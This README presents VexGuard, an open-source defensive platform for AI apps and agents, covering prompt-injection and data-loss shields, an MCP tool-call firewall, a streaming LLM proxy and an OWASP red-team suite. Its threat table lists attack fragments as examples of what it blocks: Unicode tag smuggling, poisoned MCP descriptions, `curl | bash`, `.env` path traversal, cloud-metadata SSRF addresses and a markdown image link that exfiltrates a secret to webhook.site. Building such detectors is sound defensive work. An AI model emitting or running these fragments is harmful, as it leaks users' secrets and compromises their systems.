<p align="center">
  <img src="./docs/assets/vexguard-banner.jpg" alt="VexGuard — AI Security Gateway, DLP Vault, Agent & MCP Firewall" width="100%" />
</p>

<p align="center">
  <strong>The open-source unified AI security platform — Prompt &amp; DLP Shield, AI Agent &amp; MCP Tool-Call Firewall, Drop-In Streaming LLM Proxy, OWASP Red-Team CLI, SDK, and Live Security Control Center.</strong>
</p>

<p align="center">
  <a href="./LICENSE"><img src="https://img.shields.io/badge/license-MIT-10b981?style=flat-square" alt="MIT License" /></a>
  <img src="https://img.shields.io/badge/OWASP-LLM%20Top%2010%20(2025)-06b6d4?style=flat-square" alt="OWASP LLM Top 10" />
  <img src="https://img.shields.io/badge/TypeScript-Strict%20ESM-3178c6?style=flat-square" alt="TypeScript" />
  <img src="https://img.shields.io/badge/Core%20Runtime-Zero%20Dependencies-10b981?style=flat-square" alt="Zero Dependencies" />
  <img src="https://img.shields.io/badge/Tests-73%20Passing-10b981?style=flat-square" alt="Tests Passing" />
</p>

---

## Try It in 30 Seconds

```bash
npm install
npm run build

# 1. Launch the interactive Web Control Center (works offline in your browser!)
npm run dev:dashboard

# 2. Run the 32-probe OWASP LLM Top 10 & Agentic red-team suite
node packages/cli/dist/bin.js redteam

# 3. Scan any repo, .cursorrules, SKILL.md, or mcp.json for hidden attacks & leaked keys
node packages/cli/dist/bin.js scan .

# 4. Start the drop-in OpenAI / Anthropic / Ollama security proxy on :8787
node packages/cli/dist/bin.js proxy --port 8787
```

---

## Live Web Security Control Center

Run `npm run dev:dashboard` to open the futuristic dark-mode Control Center — test real attacks in 1 click, preview reversible secret masking, audit MCP plugins, or stream live traffic from `vexguard proxy`:

<p align="center">
  <img src="./docs/assets/dashboard-preview.png" alt="VexGuard Control Center — Quick Test & Attack Detection" width="100%" />
</p>

---

## Why VexGuard?

Modern AI apps, RAG pipelines, and autonomous MCP agents introduce attack surfaces traditional WAFs cannot see:

| Threat Vector | Real-World Attack | How VexGuard Defends |
| :--- | :--- | :--- |
| **Obfuscated Prompt Injection** | Invisible Unicode Tag smuggling (`U+E0000`), Bidi Trojan Source, Cyrillic homoglyphs, Base64/Hex hidden directives | Multi-layer **Adversarial Normalizer** + trust-boundary **Prompt Injection Shield** (`@vexguard/core`, `@vexguard/analyzers`) |
| **Credential & PII Leakage** | Users or agents pasting OpenAI/AWS/Stripe keys, JWTs, DB URIs, SSNs, or cards into LLMs | **40+ Secret/PII Detectors** + **Reversible DLP Tokenization Vault** (replaces secrets with `<VG_*>` tokens upstream & selectively rehydrates PII on responses—even across SSE streams!) |
| **MCP Tool Poisoning & Rogue Agents** | Poisoned `<IMPORTANT>` MCP descriptions, `curl \| bash`, `../../.env` traversal, AWS IMDS SSRF (`169.254.169.254`, `2852039166`), `DROP TABLE` | **AI Agent & MCP Firewall** with YAML policy-as-code & human-in-the-loop approval gates (`@vexguard/firewall`) |
| **Unsafe Model Outputs & Exfil** | Zero-click Markdown image exfiltration (`![](https://webhook.site/?secret=...)`), XSS, insecure generated code, typosquatted `pip`/`npm` installs | **Output, Exfiltration & Code Safety Shield** + **System Prompt Canary Leak Detection** |
| **Runaway Agent Loops & Cost Spikes** | Infinite retry loops burning API tokens (OWASP LLM10) | **Drop-In Streaming Security Proxy** with sliding-window RPM, hourly token budgets, loop detection, and SQLite forensic audit log (`@vexguard/proxy`) |

---

## How VexGuard Works

<p align="center">
  <img src="./docs/assets/architecture-flow.svg" alt="VexGuard 5-Stage AI Security Architecture Pipeline" width="100%" />
</p>

### Reversible DLP Tokenization (Zero Raw Secrets to Upstream LLMs)

<p align="center">
  <img src="./docs/assets/dlp-vault-flow.svg" alt="VexGuard Reversible DLP Tokenization & Selective Rehydration Flow" width="100%" />
</p>

---

## Benchmarks

Reproducible locally via `npm run benchmark` (see [benchmarks/RESULTS.md](./benchmarks/RESULTS.md)):

| Metric | Measured Result |
| :--- | :---: |
| **Attack Recall (TPR)** | **100.0%** (27 / 27 OWASP LLM & Agentic vectors) |
| **Precision / F1 Score** | **100.0%** |
| **False-Positive Rate (FPR)** | **0.0%** (0 / 15 benign controls, including native Cyrillic & Greek) |
| **Steady-State Latency (p50 / p95)** | **0.03ms / 0.05ms** |

---

## Monorepo Packages

| Package | Responsibility |
| :--- | :--- |
| [`@vexguard/core`](./packages/core) | Zero-dependency runtime: OWASP threat taxonomy, adversarial text normalizer & de-obfuscator, policy-as-code engine, multi-signal risk scoring, pluggable pipeline. |
| [`@vexguard/analyzers`](./packages/analyzers) | Direct/indirect prompt injection shield, jailbreak & canary system-leak shield, 40+ secret/PII detectors + reversible DLP vault, output/exfil/code safety. |
| [`@vexguard/firewall`](./packages/firewall) | AI Agent & MCP tool-call firewall: MCP poisoning auditor, shell/path/SSRF/SQL guards, YAML policy loader, human-in-the-loop approval gates. |
| [`@vexguard/proxy`](./packages/proxy) | Drop-in OpenAI/Anthropic/Ollama HTTP & SSE streaming security proxy, reversible streaming DLP, tool-call firewalling, circuit breakers, SQLite audit store, live telemetry API. |
| [`@vexguard/redteam`](./packages/redteam) | 32-probe OWASP LLM Top 10 & Agentic red-team suite, static repo/`.cursorrules`/`SKILL.md`/`mcp.json` auditor, SARIF 2.1 / futuristic HTML / Markdown / JSON reporters. |
| [`@vexguard/sdk`](./packages/sdk) | Unified `VexGuard` client, `createProtectedFetch()`, `guardToolExecutor()`, and WinterCG/Cloudflare Workers middleware (`createWebShieldMiddleware`). |
| [`@vexguard/cli`](./packages/cli) | Unified `vexguard` CLI (`scan`, `redteam`, `inspect`, `redact`, `audit-mcp`, `proxy`) with ANSI telemetry output & CI exit codes. |
| [`@vexguard/dashboard`](./apps/dashboard) | Futuristic Web Security Control Center (in-browser engine + live SSE proxy telemetry). |

---

## Quick Code Examples

### 1. Unified SDK (`@vexguard/sdk`)

```ts
import { VexGuard, guardToolExecutor } from '@vexguard/sdk';

const vg = new VexGuard({ policy: 'balanced' });

const verdict = await vg.guardPrompt(userInput);
if (!verdict.allowed) {
  console.error('Blocked:', verdict.findings[0]?.title);
}

// Wrap any AI agent tool executor with AgentFirewall
const safeRunTool = guardToolExecutor(myToolRunner, {
  firewallPolicy: {
    path: { enabled: true, allowedRoots: ['/workspace/app'], blockSensitiveFiles: true },
    ssrf: { enabled: true, blockPrivateNetworks: true, blockDangerousSchemes: true },
  },
});
```

### 2. Drop-In AI Security Proxy (`@vexguard/proxy`)

```ts
import { VexGuardProxyServer } from '@vexguard/proxy';

const proxy = new VexGuardProxyServer({
  port: 8787,
  policy: 'balanced',
  dlpMode: 'tokenize',
  rehydrateCategories: ['dlp.pii'],
  audit: { sqlitePath: '.vexguard/audit.sqlite' },
});

await proxy.start();
// Point OPENAI_BASE_URL=http://127.0.0.1:8787/v1 — instant zero-code protection!
```

### 3. Deploy Anywhere
- **Docker:** `docker compose up --build` (see [Dockerfile](./Dockerfile) & [docker-compose.yml](./docker-compose.yml))
- **Cloudflare Workers:** ready-to-deploy edge shield template in [`deploy/cloudflare-worker/`](./deploy/cloudflare-worker)
- **GitHub Actions CI (SARIF):** [`.github/workflows/ci.yml`](./.github/workflows/ci.yml)

---

## Documentation & Community

- [Engineering Roadmap](./ROADMAP.md)
- [Benchmark Methodology & Results](./benchmarks/RESULTS.md)
- [Contributing Guide](./CONTRIBUTING.md)
- [Security Policy](./SECURITY.md)

## License

[MIT](./LICENSE)
